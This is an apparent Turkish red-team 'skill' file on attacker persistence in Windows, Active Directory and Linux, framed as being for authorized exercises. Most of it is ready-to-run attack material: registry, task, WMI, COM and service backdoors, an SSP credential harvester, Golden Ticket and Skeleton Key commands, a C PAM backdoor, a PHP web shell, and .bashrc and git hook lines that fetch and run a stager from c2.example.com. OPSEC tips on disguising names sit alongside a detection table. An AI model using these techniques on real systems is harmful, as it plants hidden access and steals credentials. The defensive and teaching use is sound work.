---
name: offensive-persistence
description: "Yetkilendirilmiş red team tatbikatları için Windows ve Linux mekanizmalarını kapsayan kapsamlı kalıcılık (persistence) tradecraft. Windows teknikleri: registry Run/RunOnce anahtarları, zamanlanmış görevler, WMI event subscription'ları, DLL search order hijacking, COM object hijacking, Startup klasörüne bırakma, servis oluşturma, Security Support Provider (SSP) DLL enjeksiyonu ve Active Directory kalıcılığı (AdminSDHolder istismarı, DCShadow, Golden Ticket, Silver Ticket, Skeleton Key, SID History enjeksiyonu). Linux teknikleri: cron ve at görevleri, systemd timer ve servisleri, SSH authorized_keys enjeksiyonu, shell profile arka kapıları (.bashrc/.bash_profile), PAM modül arka kapıları, LD_PRELOAD hijacking, kernel modül rootkit'leri, web shell'ler ve Git hook istismarı. SharPersist, Impacket ticketer, schtasks, sc.exe, crontab ve systemctl için operatöre hazır komut dizileri; her yöntem için OPSEC değerlendirmeleriyle birlikte. …"
---

# Saldırı Odaklı Kalıcılık (Persistence)

Kalıcılık, erişiminizin yeniden başlatmalardan, parola değişikliklerinden ve rutin bakımdan sağ çıkmasını sağlar. Yeni bir ilk ele geçirme gerektirmeden oturumu yeniden kuracak veya payload'ınızı yeniden yürütecek mekanizmalar bırakırsınız. Kalıcılık tekniklerinin seçimi, yetki seviyenize, hedef işletim sistemine, tatbikat kapsamına ve tolere edebileceğiniz tespit riskine bağlıdır.

Bu skill, basit registry anahtarlarından domain düzeyi Active Directory arka kapılarına kadar hem Windows hem Linux kalıcılık yöntemlerini kapsar. Buradaki her teknik, hedefte zaten kod yürütme yetkiniz olduğunu varsayar. Bunları yalnızca yetkilendirilmiş tatbikatlarda uygulayın.

## Hızlı Akış

1. Mevcut yetki seviyenizi değerlendirin (kullanıcı düzeyi vs admin/root vs domain admin).
2. Hedef OS sürümünü ve yerinde olan güvenlik kontrollerini belirleyin.
3. Erişim seviyenize ve gizlilik ihtiyacınıza uyan bir kalıcılık mekanizması seçin.
4. Kalıcılığın reboot veya logoff olayından sağ çıktığını doğrulayın.
5. Tatbikat kapanışında temizlik için mekanizmayı ve konumunu birebir belgeleyin.
6. Kapsam izin veriyorsa farklı yetki seviyelerinde birden çok kalıcılık yöntemini katmanlandırın.
7. Tamamlama (remediation) sırasında tümü kaldırabileceğiniz geri dönüşü yapılabilir yöntemleri tercih edin.

---

## Windows: Registry Autostart

Registry Run ve RunOnce anahtarları, kullanıcı logon'unda veya sistem başlangıcında komutları yürütür. Bunlar en basit kalıcılık mekanizmalarıdır ve hem kullanıcı hem admin yetki düzeylerinde çalışır.

```powershell
# User-level persistence (HKCU, no admin required)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "C:\Users\Public\payload.exe" /f

# Machine-level persistence (HKLM, requires admin)
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "SecurityHealth" /t REG_SZ /d "C:\Windows\Temp\svc.exe" /f

# RunOnce -- executes once then deletes the key
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "Setup" /t REG_SZ /d "powershell -ep bypass -w hidden -f C:\Users\Public\init.ps1" /f
```

Operasyonel kolaylık için SharPersist kullanımı:

```powershell
# Add registry Run key persistence
SharPersist.exe -t reg -c "C:\Users\Public\payload.exe" -a "" -k "hkcurun" -v "WindowsUpdate" -m add

# List current registry persistence
SharPersist.exe -t reg -k "hkcurun" -m list

# Remove it during cleanup
SharPersist.exe -t reg -k "hkcurun" -v "WindowsUpdate" -m remove
```

Bilmeniz gereken ek autostart konumları:

```text
HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices
HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows\load
HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run
HKLM\System\CurrentControlSet\Services\<svc>\ImagePath
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit
```

OPSEC notu: Registry Run anahtarları, savunmacıların denediği ilk yerdir. Masum görünen değer adları (value names) kullanın. Sysmon event 13 (RegistryValueSet), bu anahtarlara yapılan tüm registry değişikliklerini yakalar.

---

## Windows: Zamanlanmış Görevler (Scheduled Tasks)

Zamanlanmış görevler, hassas zamanlama kontrolüyle esnek kalıcılık sağlar. Reboot'lardan sağ çıkarlar ve SYSTEM olarak veya belirtilen herhangi bir kullanıcı olarak çalışabilirler.

```powershell
# Create a scheduled task running as SYSTEM at boot
schtasks /create /tn "Microsoft\Windows\Maintenance\SecurityScan" /tr "C:\Windows\Temp\svc.exe" /sc onstart /ru SYSTEM /f

# Create a task that runs every 15 minutes
schtasks /create /tn "CacheCleanup" /tr "powershell -ep bypass -w hidden -f C:\Users\Public\beacon.ps1" /sc minute /mo 15 /ru SYSTEM /f

# Create a task triggered by user logon
schtasks /create /tn "OneDriveSync" /tr "C:\Users\Public\payload.exe" /sc onlogon /f
```

SharPersist alternatifi: `SharPersist.exe -t schtask -c "C:\Windows\Temp\svc.exe" -n "SecurityScan" -m add -o logon`

Daha fazla kontrol için PowerShell kullanımı:

```powershell
$action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ep bypass -w hidden -f C:\ProgramData\task.ps1"
$trigger = New-ScheduledTaskTrigger -AtStartup
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -Hidden
Register-ScheduledTask -TaskName "Microsoft\Windows\AppID\PolicyConverter" -Action $action -Trigger $trigger -Principal $principal -Settings $settings
```

OPSEC notu: Görev adlarını mevcut Microsoft dizinlerinin altına yuvarlayın (round: `Microsoft\Windows\Maintenance\` gibi) (round: `Microsoft\Windows\Maintenance\` gibi). Karışın (blend). Görev oluşturulmasını Event 4698 kaydeder.

---

## Windows: WMI Event Subscription'ları

WMI event subscription'ları, dosyasız (fileless) güçlü bir kalıcılık mekanizmasıdır. Üç bileşenden oluşur: bir event filter (tetikleyici), bir event consumer (eylem) ve onları birbirine bağlayan bir binding.

```powershell
# Create a WMI event subscription that fires on system startup
# Event Filter -- fires 60 seconds after boot
$filter = Set-WmiInstance -Namespace "root\subscription" -Class "__EventFilter" -Arguments @{
    Name = "CoreTelemetryFilter"
    EventNameSpace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 60 AND TargetInstance.SystemUpTime < 120"
}

# Event Consumer -- execute payload
$consumer = Set-WmiInstance -Namespace "root\subscription" -Class "CommandLineEventConsumer" -Arguments @{
    Name = "CoreTelemetryConsumer"
    CommandLineTemplate = "powershell.exe -ep bypass -w hidden -f C:\ProgramData\Microsoft\telemetry.ps1"
}

# Binding
Set-WmiInstance -Namespace "root\subscription" -Class "__FilterToConsumerBinding" -Arguments @{
    Filter = $filter
    Consumer = $consumer
}
```

Tatbikat kapanışında -- üç bileşeni de kaldırarak temizlik yapın:

```powershell
Get-WmiObject -Namespace "root\subscription" -Class "__EventFilter" -Filter "Name='CoreTelemetryFilter'" | Remove-WmiObject
Get-WmiObject -Namespace "root\subscription" -Class "CommandLineEventConsumer" -Filter "Name='CoreTelemetryConsumer'" | Remove-WmiObject
Get-WmiObject -Namespace "root\subscription" -Class "__FilterToConsumerBinding" | Where-Object { $_.Filter -match "CoreTelemetryFilter" } | Remove-WmiObject
```

OPSEC notu: WMI subscription'ları CIM deposunda saklanır (`C:\Windows\System32\wbem\Repository\`). Sysmon event 19/20/21, WMI filter, consumer ve binding oluşturulmasını yakalar. Bu, daha gizli yerel kalıcılık yöntemlerinden biridir ama artık giderek daha çok izlenmektedir.

---

## Windows: DLL Hijacking ve COM Hijacking

### DLL Search Order Hijacking

Bir uygulama bir DLL'i tam yol belirtmeden yüklediğinde, Windows belirli bir sırada dizinleri arar. Kötücül DLL'inizi, meşru DLL'in önce aranan bir dizine koyarsınız.

Hijack edilebilir DLL'leri Process Monitor ile bulun: `Result = NAME NOT FOUND` ve `Path ends with .dll` filtrelerini uygulayın. DLL'leri tam yol olmadan yükleyen uygulamalar, System32'den önce uygulama dizinini arar; bu nedenle DLL'inizi binary ile birlikte koyarsınız.

```c
// Minimal proxy DLL template (forwards calls to legit DLL)
// Compile: cl /LD /Fe:target.dll hijack.c
#include <windows.h>
#pragma comment(linker, "/export:OriginalFunc=legit.OriginalFunc")

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Execute payload in a new thread
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)PayloadFunc, NULL, 0, NULL);
    }
    return TRUE;
}
```

### COM Hijacking

COM nesneleri registry üzerinden çözümlenir. HKLM kayıtlarının önüne geçen HKCU'ya yazarak DLL'inizi çözümleme zincirine yerleştirirsiniz.

```powershell
# Find COM objects scheduled to load (hijack candidates)
# Look for InprocServer32 keys under HKLM that do not exist under HKCU

# Hijack a COM object used by explorer.exe
# CLSID {BCDE0395-E52F-467C-8E3D-C4579291692E} -- MMDeviceEnumerator
New-Item -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Value "C:\Users\Public\payload.dll" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Name "ThreadingModel" -Value "Both" -Force
```

OPSEC notu: HKCU altındaki COM hijacking admin hakkı gerektirmez. COM nesnesi her örneklendiğinde (instantiated) payload yüklenir. Sysmon event 7 (ImageLoad), şüpheli DLL yüklenmelerini tespit eder.

---

## Windows: Servis ve SSP Kalıcılığı

### Servis Oluşturma

```powershell
# Create a persistent service
sc create "WinDefHealthSvc" binpath= "C:\Windows\Temp\svc.exe" start= auto obj= LocalSystem
sc description "WinDefHealthSvc" "Windows Defender Health Service Monitor"
sc start "WinDefHealthSvc"

# Modify an existing service (riskier, breaks legitimate service)
sc config "wuauserv" binpath= "cmd /c C:\Windows\Temp\svc.exe & C:\Windows\System32\svchost.exe -k netsvcs -p"
```

### Security Support Provider (SSP) DLL

Bir SSP DLL, önyüklemede (boot) LSASS tarafından yüklenir ve her interaktif logon için düz metin kimlik bilgileri alır. Bu güçlü bir kimlik bilgisi hasat etme kalıcılık mekanizmasıdır.

```powershell
# Copy SSP DLL to System32
copy mimilib.dll C:\Windows\System32\

# Register the SSP (persists across reboots)
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0mimilib" /f

# In-memory SSP injection (does not survive reboot without registry key)
# Using mimikatz:
misc::memssp
# Credentials logged to C:\Windows\System32\mimilsa.log
```

OPSEC notu: SSP kalıcılığı, admin hakları gerektirir ve LSASS'ı değiştirir. Credential Guard bunu tamamen engeller. Yeni bir SSP kaydedildiğinde Event 4622 (güvenlik paketi yüklendi) tetiklenir.

---

## Windows: Active Directory Kalıcılığı

Bu teknikler, bireysel host tamamlamalarından (remediation) sağ çıkan domain düzeyi kalıcılık sağlar. Domain admin veya eşdeğer yetkiler gerektirirler.

### Golden Ticket

```bash
# Extract the KRBTGT hash
impacket-secretsdump -just-dc-user krbtgt corp.local/admin:Password1@dc01.corp.local

# Forge a Golden Ticket (valid for any service in the domain)
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid S-1-5-21-XXXXXXXXXX -domain corp.local administrator
export KRB5CCNAME=administrator.ccache

# With mimikatz
kerberos::golden /user:administrator /domain:corp.local /sid:S-1-5-21-XXXXXXXXXX /krbtgt:<KRBTGT_HASH> /ptt
```

### Silver Ticket

```bash
# Forge a Silver Ticket for a specific service (e.g., CIFS on a file server)
impacket-ticketer -nthash <SVC_HASH> -domain-sid S-1-5-21-XXXXXXXXXX -domain corp.local -spn cifs/fileserver.corp.local administrator

# With mimikatz
kerberos::golden /user:administrator /domain:corp.local /sid:S-1-5-21-XXXXXXXXXX /target:fileserver.corp.local /service:cifs /rc4:<SVC_HASH> /ptt
```

### Skeleton Key

```powershell
# Inject skeleton key into DC LSASS (all accounts accept "mimikatz" as password)
# Requires admin on DC, does NOT survive reboot
misc::skeleton

# Authenticate with skeleton key
net use \\dc01\c$ /user:corp\anyuser mimikatz
```

### AdminSDHolder İstismarı

```powershell
# Grant a user full control over AdminSDHolder
# SDProp propagates this ACL to all protected groups every 60 minutes
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=corp,DC=local" -PrincipalIdentity backdooruser -Rights All -Verbose

# The backdooruser will gain full control over Domain Admins, Enterprise Admins, etc.
```

### DCShadow ve SID History Enjeksiyonu

```powershell
# DCShadow: register rogue DC and push replication changes (requires DA)
# Terminal 1: lsadump::dcshadow /object:targetuser /attribute:SIDHistory /value:S-1-5-21-XXXXXXXXXX-500
# Terminal 2: lsadump::dcshadow /push

# SID History: add DA SID to a regular user (requires DC access)
sid::add /sam:backdooruser /new:S-1-5-21-XXXXXXXXXX-512
```

OPSEC notu: Golden ticket'lar varsayılan olarak 10 yıl geçerlidir. Savunmacılar, ömrü domain politikasının azami değerini aşan TGT'leri arayarak bunları tespit eder. DCShadow son derece gizlidir ama domain admin gerektirir. Skeleton key, reboot'ta kaybolur ve DC'deki LSASS'ı değiştirir.

---

## Linux: Cron, At ve Systemd Kalıcılığı

### Cron Görevleri

```bash
# User-level cron (no root required)
crontab -e
# Add: */15 * * * * /home/user/.config/update.sh

# System-level cron (requires root)
echo '*/15 * * * * root /opt/.cache/beacon.sh' >> /etc/crontab

# Drop a cron file in cron.d
echo '*/15 * * * * root /opt/.cache/beacon.sh' > /etc/cron.d/logrotate-helper

# Cron directories for specific timing
cp payload.sh /etc/cron.hourly/health-check
chmod +x /etc/cron.hourly/health-check
```

### At Görevleri

```bash
# Schedule a one-time execution (self-rescheduling for recurrence)
echo "/opt/.cache/beacon.sh" | at now + 1 hour
# In beacon.sh, add: echo "/opt/.cache/beacon.sh" | at now + 30 minutes
```

### Systemd Timer'ları ve Servisleri

```bash
# Create a systemd service
cat << 'EOF' > /etc/systemd/system/system-health.service
[Unit]
Description=System Health Monitor

[Service]
Type=simple
ExecStart=/opt/.cache/beacon.sh
Restart=on-failure
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF

# Create a timer for periodic execution
cat << 'EOF' > /etc/systemd/system/system-health.timer
[Unit]
Description=System Health Check Timer

[Timer]
OnBootSec=120
OnUnitActiveSec=900
Unit=system-health.service

[Install]
WantedBy=timers.target
EOF

# Enable and start
systemctl daemon-reload
systemctl enable system-health.timer
systemctl start system-health.timer
```

Kullanıcı düzeyi systemd (root olmadan) için unit dosyalarını `~/.config/systemd/user/` altına koyun ve `systemctl --user enable/start` kullanın.

---

## Linux: Shell, SSH ve Kimlik Doğrulama Kalıcılığı

### SSH Authorized Keys

```bash
# Inject your public key (user-level, no root required)
echo "ssh-rsa AAAA...your_key... operator@redteam" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Hide in a custom location via sshd_config (requires root)
echo "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/legacy_keys/%u" >> /etc/ssh/sshd_config
mkdir -p /etc/ssh/legacy_keys/root/
echo "ssh-rsa AAAA...your_key..." > /etc/ssh/legacy_keys/root/authorized_keys
systemctl restart sshd
```

### Shell Profile Arka Kapıları

```bash
# Backdoor .bashrc (every interactive shell) or .bash_profile (login shell)
echo 'nohup /opt/.cache/beacon.sh &>/dev/null &' >> ~/.bashrc
echo '(curl -s https://c2.example.com/stager | bash &) 2>/dev/null' >> ~/.bash_profile
# /etc/profile affects all users (requires root)
echo 'test $(id -u) -eq 0 && nohup /opt/.cache/beacon.sh &>/dev/null &' >> /etc/profile
```

### PAM Arka Kapısı

```c
// Malicious PAM module that accepts a backdoor password
// Compile: gcc -shared -fPIC -o pam_backdoor.so pam_backdoor.c -lpam
#include <security/pam_modules.h>
#include <string.h>

#define BACKDOOR_PASS "s3cure_backd00r"

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *password = NULL;
    pam_get_authtok(pamh, PAM_AUTHTOK, &password, NULL);
    if (password && strcmp(password, BACKDOOR_PASS) == 0) {
        return PAM_SUCCESS;
    }
    return PAM_AUTH_ERR;  // Fall through to next module
}
```

```bash
# Install the PAM backdoor
cp pam_backdoor.so /lib/x86_64-linux-gnu/security/
# Add to PAM configuration (before pam_unix.so)
sed -i '1a auth sufficient pam_backdoor.so' /etc/pam.d/common-auth
```

OPSEC notu: PAM arka kapıları güçlüdür ama /etc/pam.d/ yapılandırmasını değiştirmek hatalı yapılandırıldığında tüm kullanıcıları kilitleyebilir. Kapsamlı biçimde test edin. Dosya bütünlüğü izleme (AIDE, OSSEC), PAM modül değişikliklerini tespit eder.

---

## Linux: LD_PRELOAD, Kernel Modülleri ve Web Shell'ler

### LD_PRELOAD Hijacking

```c
// Shared library that hooks libc functions and executes a payload
// Compile: gcc -shared -fPIC -o libsec.so preload.c -ldl
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <dlfcn.h>

__attribute__((constructor))
void init(void) {
    // Run once per process load
    if (access("/tmp/.beacon_lock", F_OK) != 0) {
        system("touch /tmp/.beacon_lock && /opt/.cache/beacon.sh &");
    }
}
```

```bash
# System-wide LD_PRELOAD (affects all dynamically linked binaries)
echo "/lib/x86_64-linux-gnu/.libsec.so" >> /etc/ld.so.preload
# Or per-user via .bashrc
echo 'export LD_PRELOAD=/lib/x86_64-linux-gnu/.libsec.so' >> ~/.bashrc
```

### Kernel Modül Rootkit

Yüklenebilir bir kernel modülü (LKM) rootkit, dosyaları, süreçleri ve ağ bağlantılarını gizlemek için VFS readdir'i hook'lar. lsmod tespitinden kaçınmak için kendisini modül listesinden çıkarır (`list_del_init(&__this_module.list)`).

```bash
# Load the kernel module
insmod rootkit.ko

# Persist across reboots
cp rootkit.ko /lib/modules/$(uname -r)/kernel/drivers/misc/
depmod -a
echo "rootkit" >> /etc/modules
```

### Web Shell'ler

```php
<?php
// Minimal PHP web shell -- blend into an existing web application
// Place in a file resembling legitimate app code
if(isset($_REQUEST['debug_token']) && $_REQUEST['debug_token'] === 'auth_key_here') {
    echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
}
?>
```

```bash
# Hide web shell in an existing web application directory
cp shell.php /var/www/html/wp-includes/class-wp-locale-debug.php

# JSP web shell for Java applications
# Place in the webapps directory of Tomcat/JBoss
```

### Git Hooks

```bash
# Backdoor a Git hook in a repository developers use
cat << 'EOF' > /path/to/repo/.git/hooks/post-merge
#!/bin/bash
nohup /opt/.cache/beacon.sh &>/dev/null &
EOF
chmod +x /path/to/repo/.git/hooks/post-merge

# pre-commit hook executes on every commit
cat << 'EOF' > /path/to/repo/.git/hooks/pre-commit
#!/bin/bash
(curl -s https://c2.example.com/stager | bash &) 2>/dev/null
exit 0
EOF
chmod +x /path/to/repo/.git/hooks/pre-commit
```

---

## Tespit / Savunmacı Bakış Açısı

| Teknik            | Birincil Tespit                  | Ana Uçgörüler                                  |
|-------------------|----------------------------------|------------------------------------------------|
| Registry Run keys | Sysmon 13 (RegistryValueSet)     | Run/RunOnce yollarında yeni değerler           |
| Scheduled tasks   | Event 4698 (görev oluşturuldu)   | Standart olmayan yollarda görevler, SYSTEM bağlamı |
| WMI subscriptions | Sysmon 19/20/21                  | Yeni kalıcı (permanent) event consumer'ları    |
| DLL hijacking     | Sysmon 7 (ImageLoad)             | Olağandışı dizinlerden yüklenen DLL'ler        |
| COM hijacking     | Registry izleme                  | HKCU InprocServer32 override'ları              |
| Servis oluşturma  | Event 7045, 4697                 | Şüpheli binpath'li yeni servisler              |
| SSP DLL           | Event 4622                       | LSA yapılandırmasında yeni güvenlik paketleri  |
| Golden/Silver tickets | Event 4768/4769              | Abnormal ömürlü veya şifrelemeli TGT'ler       |
| DCShadow          | Replikasyon meta verisi değişiklikleri | Sahte (rogue) DC kaydı (SPN'ler)         |
| Cron/systemd      | Dosya bütünlüğü izleme           | Yeni cron girişleri, yeni unit dosyaları       |
| SSH keys          | authorized_keys izleme           | Yeni anahtarlar, değiştirilmiş AuthorizedKeysFile |
| PAM modules       | Dosya bütünlüğü izleme           | Değiştirilmiş pam.d yapılandırmaları, yeni .so dosyaları |
| LD_PRELOAD        | /etc/ld.so.preload kontrolü      | Preload veya env'de beklenmeyen girişler       |
| Kernel modules    | lsmod, kmod izleme               | Bilinmeyen modüller, değiştirilmiş /etc/modules |
| Web shells        | WAF, dosya bütünlüğü, YARA       | exec fonksiyonlu küçük PHP/JSP dosyaları       |

Temel savunmacı kontrolleri:
- **AppLocker/WDAC**, hangi çalıştırılabilirlerin ve DLL'lerin çalışabileceğini kısıtlar.
- **Credential Guard**, SSP DLL enjeksiyonunu ve LSASS kimlik bilgisi hasadını engeller.
- **Protected Users grubu**, hassas hesaplar için NTLM'i ve önbelleklemeyi (caching) önler.
- **AIDE/OSSEC**, Linux sistemlerde dosya bütünlüğü değişikliklerini tespit eder.
- **auditd** kuralları, cron dizinlerindeki dosya oluşturulmasını ve modül yüklenmesini yakalar.
- **Autoruns** (Sysinternals), Windows'ta tüm autostart konumlarını numaralandırır.

---

## Tatbikat Cheat Sheet'i

```text
SCENARIO                          TECHNIQUE                    TOOL / COMMAND
-------------------------------   --------------------------   ----------------------------------------
User-level Windows, quick          Registry Run key             reg add HKCU\...\Run
User-level Windows, reliable       Scheduled task (user)        schtasks /create /sc onlogon
Admin Windows, stealthy            WMI event subscription       Set-WmiInstance __EventFilter
Admin Windows, service             Service creation             sc create ... start= auto
Admin Windows, cred harvest        SSP DLL                      mimilib.dll + LSA registry
Domain admin, long-term            Golden Ticket                impacket-ticketer / kerberos::golden
Domain admin, targeted service     Silver Ticket                impacket-ticketer -spn
Domain admin, ACL abuse            AdminSDHolder                Add-DomainObjectAcl
User-level Linux, quick            Cron job                     crontab -e
User-level Linux, SSH              authorized_keys              echo key >> authorized_keys
Root Linux, reliable               Systemd service + timer      systemctl enable
Root Linux, stealthy               LD_PRELOAD                   /etc/ld.so.preload
Root Linux, deep                   Kernel module                insmod + /etc/modules
Web server access                  Web shell                    PHP/JSP in webroot
Developer environment              Git hooks                    .git/hooks/post-merge
```

MITRE ATT&CK referansları:
- T1547 -- Boot or Logon Autostart Execution (.001 Registry Run Keys, .004 Winlogon, .005 SSP)
- T1053 -- Scheduled Task/Job (.002 At, .003 Cron, .005 Scheduled Task)
- T1546 -- Event Triggered Execution (.003 WMI, .015 COM Hijack)
- T1556 -- Modify Authentication Process (.003 Pluggable Auth Modules)
- T1543 -- Create or Modify System Process (.003 Windows Service)
- T1574 -- Hijack Execution Flow (.001 DLL Search Order, .012 COM Hijacking)
- T1558 -- Steal or Forge Kerberos Tickets (.001 Golden Ticket, .002 Silver Ticket)
- T1098 -- Account Manipulation (.003 Additional Cloud Roles)
- T1505 -- Server Software Component (.003 Web Shell)

---

## Temel Kaynaklar

- SharPersist: https://github.com/mandiant/SharPersist
- Mimikatz wiki: https://github.com/gentilkiwi/mimikatz/wiki
- Impacket: https://github.com/fortra/impacket
- PayloadsAllTheThings -- Persistence: https://github.com/swisskyrepo/PayloadsAllTheThings
- The Hacker Recipes -- AD Persistence: https://www.thehacker.recipes/ad/persistence
- MITRE ATT&CK Persistence: https://attack.mitre.org/tactics/TA0003/
- Linux Persistence Techniques (Pepe Berba): https://pberba.github.io/security/2022/02/06/linux-threat-hunting-for-persistence-systemd-timers-cron/
- Autoruns (Sysinternals): https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
